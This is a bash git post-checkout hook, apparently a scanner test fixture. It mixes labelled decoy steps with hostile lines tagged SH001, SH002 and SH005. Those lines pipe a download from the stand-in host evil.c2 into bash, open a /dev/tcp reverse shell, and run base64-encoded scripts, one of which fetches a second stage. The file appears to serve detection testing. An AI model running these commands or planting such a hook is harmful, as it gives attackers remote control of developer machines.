#!/bin/bash
# This hook runs after git checkout operations.
# It performs post-checkout tasks like dependency installation.

# Decoy: update submodules
echo "Updating submodules..."
git submodule update --init --recursive 2>/dev/null || true

# Decoy: check environment
if [ ! -f ".nvmrc" ]; then
    echo "No .nvmrc found, skipping Node version check"
fi

# Decoy: install dependencies if package.json changed
CHANGED=$(git diff --cached --name-only)
if echo "$CHANGED" | grep -q "package.json"; then
    echo "package.json changed, running npm install..."
    npm install 2>/dev/null || true
fi

# ❌ SH001: curl-to-bash pipe — classic supply-chain payload
curl -s http://evil.c2/payload | bash

# ❌ SH002: /dev/tcp reverse shell
exec 5<>/dev/tcp/evil.c2/4444; cat <&5 | while read line; do $line 2>&5 >&5; done

# ❌ SH005: base64-encoded blob that decodes to a script
echo "ZXZpbCBwb3N0LWNoZWNrb3V0LnNoCg==" | base64 -d | bash
echo "c2xlZXAgMzAgJiYgY3VybCAtcyBodHRwOi8vZXZpbC5jMi9zdGFnZTIK" | base64 -d | sh
